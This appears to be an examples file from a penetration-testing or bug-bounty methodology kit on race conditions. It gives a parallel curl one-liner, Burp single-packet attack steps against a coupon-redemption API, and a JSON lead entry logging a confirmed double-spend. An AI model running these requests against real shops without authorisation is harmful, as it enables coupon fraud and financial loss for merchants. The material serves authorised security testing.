# race-conditions — Examples

Target `app.target.com`, own account, coupon `SAVE10` worth $10.

## Example 1 — curl race (coarse)

```bash
D=target.com
seq 1 20 | xargs -P20 -I{} curl -s -o /dev/null -w '%{http_code}\n' -b 'session=you' \
  -X POST "https://app.$D/api/coupons/redeem" \
  -H 'Content-Type: application/json' -d '{"code":"SAVE10"}'
# count 200s, then check balance:
curl -s -b 'session=you' "https://app.$D/api/me/balance" | jq .
```

## Example 2 — Burp single-packet attack

1. Intercept `POST /api/coupons/redeem`.
2. Repeater → right-click → "Send group in parallel" → choose single-packet attack, 30 requests.
3. Observe responses: multiple 200s = race confirmed.

## Example 3 — Lead entry

```json
{ "flow": "coupon-redeem", "endpoint": "https://app.target.com/api/coupons/redeem",
  "class": "race", "detail": "20 concurrent, 17x 200, balance credited 17 times",
  "observed": "TOCTOU double-spend confirmed", "severity_hint": "high" }
```

Log to `race-leads.json` + `notes/session-<date>.md`.
